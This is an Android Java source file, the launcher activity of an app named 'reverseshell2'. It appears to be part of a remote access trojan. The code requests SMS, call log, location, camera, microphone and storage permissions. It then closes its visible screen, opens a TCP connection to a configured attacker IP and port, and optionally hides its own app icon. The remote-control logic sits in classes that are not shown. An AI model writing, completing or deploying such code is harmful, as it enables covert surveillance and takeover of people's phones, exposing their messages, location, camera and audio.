package com.example.reverseshell2;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;

import androidx.appcompat.app.AppCompatActivity;

import java.util.ArrayList;
import java.util.List;

/**
 * Launcher / bootstrapper.
 *
 * targetSdkVersion is now 23+, so dangerous permissions must be requested at
 * runtime on Android 6.0+: the old install-time grant model is gone. All
 * requested up front, then the connection starts.
 */
public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";

    private static final int PERMISSION_REQUEST = 42;
    private static final String[] REQUIRED_PERMISSIONS = {
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            List<String> missing = new ArrayList<>();
            for (String permission : REQUIRED_PERMISSIONS) {
                if (checkSelfPermission(permission) != PackageManager.PERMISSION_GRANTED) {
                    missing.add(permission);
                }
            }
            if (!missing.isEmpty()) {
                requestPermissions(missing.toArray(new String[0]), PERMISSION_REQUEST);
                return;  // continue in onRequestPermissionsResult
            }
        }
        startWork();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        if (requestCode == PERMISSION_REQUEST) {
            // proceed either way; individual features degrade without grants
            startWork();
        }
    }

    private void startWork() {
        finish();
        new tcpConnection(activity, context).execute(config.IP, config.port);
        overridePendingTransition(0, 0);
        if (config.icon) {
            new functions(activity).hideAppIcon(context);
        }
    }
}
